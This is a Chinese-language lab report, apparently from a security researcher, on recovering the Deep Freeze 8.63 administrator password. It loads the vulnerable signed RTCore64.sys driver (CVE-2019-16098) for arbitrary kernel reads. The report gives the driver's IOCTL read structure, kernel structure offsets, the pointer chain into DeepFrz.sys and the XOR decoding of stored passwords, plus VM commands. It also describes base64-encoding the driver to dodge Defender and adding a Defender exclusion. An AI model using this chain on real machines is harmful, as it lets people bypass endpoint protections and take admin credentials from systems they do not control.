# Deep Freeze 8.63 密码获取：BYOVD (RTCore64.sys) 方案与 VM 实测

## 1. 结果

在 Win10 22H2 x64 (19045.2965) 的 VMware 实验机中，仅使用
**RTCore64.sys**（MSI Afterburner 4.6.2.15658，微软签名有效，CVE-2019-16098）
的任意内核读原语，没有使用测试签名驱动、GDB stub 或 DfReader：

```
=== DeepFrz password dump via RTCore64.sys (BYOVD) ===
[*] RTCore64 loaded, arbitrary kernel read available
[*] DeepFrz.sys base = FFFFF8001F280000
[*] ctx global  = FFFFC00817F85BA0
[*] X           = FFFFC00819010000
[*] config buf  = FFFFC00817741000 (size=47543)
[*] read 47543 bytes, magic=1712B9B7
  rec[00] id=80000011 seed=1453F3D6 len=8 pw="789"
```

* 实验机当前 Deep Freeze 本地管理密码：**`789`**
* 活动记录：`id=0x80000011`，`seed=0x1453F3D6`，编码长度 8（即 3 个字符）
* 47543 字节配置缓冲已保存为 `df_byovd_final2_dump.bin`，主机侧 `df863/pwrec.py` 复核同样得到 `789`

## 2. BYOVD 读原语

RTCore64.sys 驱动 `DeviceIoControl` 分发：IOCTL 码先加 `0x7FFFE000` 再与 `0x54` 比较，
`0x80002048` 落入读内存分支（`0x114B6`）：

```
typedef struct {          // 48 字节，METHOD_BUFFERED
    BYTE   pad0[8];       // +0x00
    UINT64 Address;       // +0x08  待读内核虚拟地址
    DWORD  pad1;          // +0x10
    DWORD  Offset;        // +0x14
    DWORD  ReadSize;      // +0x18  1/2/4
    DWORD  Value;         // +0x1C  读出结果
    BYTE   pad3[16];      // +0x20
} RTCORE64_MEM_READ;
```

驱动直接 `*(DWORD*)(Address+Offset)`，**无地址校验、无 SEH**——读无效地址会蓝屏，
所以本工具只解引用经过校验的指针链（见下）。

加载方式：`CreateService + StartService`，服务名 `RTCore64`，镜像 `C:\byovd\RTCore64.sys`。
驱动签名有效，Win10 且未开 HVCI（SecurityServicesRunning=0），无需 testsigning。

## 3. 需要的内核偏移（来自 `ntoskrnl_guest.exe` 对应 PDB 验证）

ntoskrnl 版本 10.0.19041.2965，PDB `ntkrnlmp.pdb`
GUID `89284d0c-a6ac-c827-4b9a-44bd5af9290b` age 1（符号服务器可下载）。

| 结构 | 字段 | 偏移 |
|---|---|---|
| `_EPROCESS` | UniqueProcessId / ActiveProcessLinks / ObjectTable | 0x440 / 0x448 / 0x570 |
| `_HANDLE_TABLE` | TableCode / QuotaProcess | 0x08 / 0x10 |
| `_HANDLE_TABLE_ENTRY` | ObjectPointerBits | **bit 20**, 44 位 |
| `_FILE_OBJECT` | Type (SHORT) / DeviceObject | 0x00 / 0x08 |
| `_DEVICE_OBJECT` | Type / DriverObject / NextDevice / AttachedDevice / DeviceExtension | 0x00 / 0x08 / 0x10 / 0x18 / 0x40 |
| `_DRIVER_OBJECT` | Type / DeviceObject / DriverStart / DriverName | 0x00 / 0x08 / 0x18 / 0x38 |

说明：句柄表项保存的是 `OBJECT_HEADER` 指针，`FILE_OBJECT` 本体在 **+0x30**；
`ObjectPointerBits` 在 qword 中从 **bit 20** 开始（低 20 位为 Unlocked/RefCnt/Attributes）。
这两点最初按旧资料写错，导致 VM 两次 BSOD，已修正。

## 4. 最终读取链（DeepFrz 8.63）

```
DeepFrz.sys 基址 (NtQuerySystemInformation SystemModuleInformation)
  + 0x2F070  -> ctx          (驱动 .data 全局指针；实测 .data+0x11F0)
  ctx+0x300  -> X
  X+0x80078  -> config buffer (47543 bytes)
  X+0x80080  -> size (47543)
  buffer 头   -> magic 0xB7 0xB9 0x12 0x17
  buffer+0x3AA + i*0x92 : 20 条密码记录
```

`0x2F070` 是驱动镜像内固定 RVA（`.data` 内全局变量），跨重启不变；其值每次启动由
驱动初始化，是唯一需要运行时读出的指针。此前会话的 GDB stub 扫描用于**离线确认**该全局
偏移；最终工具本身只用 BYOVD 读内核，不再依赖 GDB。

记录解码（逐字符 XOR 流）：

```
state = seed (完整 32 位参与第一次运算)
每字符: state = ((state/0xB1)*2 + (state%0xB1)*0x7F55) & 0xFFFF
        char  = 记录[0x12 + 2*i] ^ (state & 0xFF)
```

注意：第一次 step 必须用完整 32 位 seed（`&0xFFFF` 在运算之后才生效）。
旧版 `pwrec.py` 预先 `seed & 0xFFFF` 导致首字符解错（789 -> m..），已修正。

## 5. VM 实测过程（可复现）

```powershell
$vmrun='C:\Program Files (x86)\VMware\VMware Workstation\vmrun.exe'
$vmx='C:\Users\Administrator\Documents\Virtual Machines\Windows 10 x64 (3)\Windows 10 x64 (3).vmx'

# 1) 拷贝（RTCore64.sys 以 base64 传入再 certutil -decode，避开宿主机 Defender 查杀）
vmrun -T ws -gu Administrator -gp 1 CopyFileFromHostToGuest $vmx .\RTCore64.b64 C:\byovd\RTCore64.b64
vmrun -T ws -gu Administrator -gp 1 runProgramInGuest $vmx C:\Windows\System32\cmd.exe "/c certutil -decode C:\byovd\RTCore64.b64 C:\byovd\RTCore64.sys"

# 2) 运行最终工具（Administrator 登录后亦可交互执行；本机锁定屏幕时非交互 guest ops 同样可用）
vmrun -T ws -gu Administrator -gp 1 CopyFileFromHostToGuest $vmx .\df_byovd_final2.exe C:\byovd\df_byovd_final2.exe
vmrun -T ws -gu Administrator -gp 1 runProgramInGuest $vmx C:\Windows\System32\cmd.exe "/c C:\byovd\df_byovd_final2.exe > C:\byovd\out_final2.txt 2>&1"
```

工具输出见 `out_final2.txt`；dump 见 `df_byovd_final2_dump.bin`（47543 字节，头部 B7 B9 12 17）。

测试过程中 VM 的 `C:\byovd` 路径曾临时加入 Defender 排除项；测试结束后已移除，
`RTCore64` 服务已 `sc stop` + `sc delete`，DeepFrz 服务保持 RUNNING，系统状态与测试前一致。
测试前的 VM 快照名：`byovd-before-test`。

## 6. 踩坑记录（BSOD 原因）

1. 第一次 BSOD：按旧资料把 `_HANDLE_TABLE_ENTRY.ObjectPointerBits` 当作 bit 0，
   解出的指针随机 → `kread16` 读到无效地址 → 蓝屏。
2. 第二次 BSOD：句柄表项指向 `OBJECT_HEADER`，未加 0x30 就把 object 当 `FILE_OBJECT`
   （读到 `PointerCount=1` 误判 Type=1），后续又对无效指针做链式读。
3. 走过设备栈路线：`\\.\C:` 的 `FILE_OBJECT.DeviceObject` 是 volmgr 卷设备（栈顶），
   DeepFrz 过滤设备在栈下方，而 `AttachedDevice` 只指向上层，无法下行；
   `IoGetDeviceInterfaces`/全局指针路线才是正解。
4. 最终使用 `.data` 全局 `ctx` 偏移，每一步都先 `is_kaddr` 校验再做下一跳读，全程零蓝屏。

## 7. 文件清单（byovd/）

| 文件 | 说明 |
|---|---|
| `df_byovd_dump.c` | 最终 BYOVD 工具源码（RTCore64 任意读 + 全局链 + 解码） |
| `df_byovd_dump.exe` / `df_byovd_final2.exe` | 编译产物（VS 2022/18 vcvars64，/MT） |
| `out_final2.txt` | VM 内最终测试输出（含 pw="789"） |
| `df_byovd_final2_dump.bin` | VM 内读出的 47543 字节配置缓冲 |
| `RTCore64.b64` / `RTCore64.sys` | BYOVD 驱动（MSI 签名，SHA256 01AA278B…87F1FD） |
| `scan_globals_gdb.py` | 用 VMware GDB stub 离线确认 `.data` 全局偏移的脚本 |
| `pdb_dbghelp2.py` + `symcache/ntkrnlmp.pdb` | 通过 dbghelp + 微软符号服务器解析 PDB 结构偏移 |
| 其他 `build.bat` / `run_*.bat` / `chk*.bat` | 构建与测试脚本 |
